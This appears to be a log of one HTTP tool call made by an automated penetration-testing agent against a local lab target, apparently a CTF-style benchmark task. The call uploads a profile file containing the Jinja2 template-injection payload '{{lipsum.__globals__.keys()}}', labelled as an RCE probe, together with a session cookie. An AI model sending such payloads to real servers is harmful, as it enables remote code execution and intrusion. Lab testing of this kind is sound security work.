# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3EL9sjx5uqdoirpvz2tDvYUxt84

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="name"

    John
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="lastname"

    Doe
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="email"

    john@example.com
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="loan_amount"

    10000.0
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="loan_term_months"

    60
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="monthly_payment"

    212.47
    ------LipsumKeysBoundary
    Content-Disposition: form-data; name="image_profile"; filename="rce_lipsum_keys.html"
    Content-Type: text/html

    {{lipsum.__globals__.keys()}}
    ------LipsumKeysBoundary--
content-type: multipart/form-data; boundary=----LipsumKeysBoundary
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: success
method: POST
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (1067 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=----LipsumKeysBoundary
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 722

------LipsumKeysBoundary
Content-Disposition: form-data; name="name"

John
------LipsumKeysBoundary
Content-Disposition: form-data; name="lastname"

Doe
------LipsumKeysBoundary
Content-Disposition: form-data; name="email"

john@example.com
------LipsumKeysBoundary
Content-Disposition: form-data; name="loan_amount"

10000.0
------LipsumKeysBoundary
Content-Disposition: form-data; name="loan_term_months"

60
------LipsumKeysBoundary
Content-Disposition: form-data; name="monthly_payment"

212.47
------LipsumKeysBoundary
Content-Disposition: form-data; name="image_profile"; filename="rce_lipsum_keys.html"
Content-Type: text/html

{{lipsum.__globals__.keys()}}
------LipsumKeysBoundary--

[info] remote 127.0.0.1:32788 is open
[info] dns: 148ns, connect: 151.999µs, server: 24.564948ms, total: 25.320399ms
[info] response: HTTP/1.1 200 OK (body size: 5256)
[info] request packet [size:1067] saved to /home/djx/yakit-projects/temp/http-request-818370476.txt
[info] response packet [size:5500] saved to /home/djx/yakit-projects/temp/http-response-376753037.txt
[info] response packet too large (5500 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: success
``````````

## STDERR

(empty)
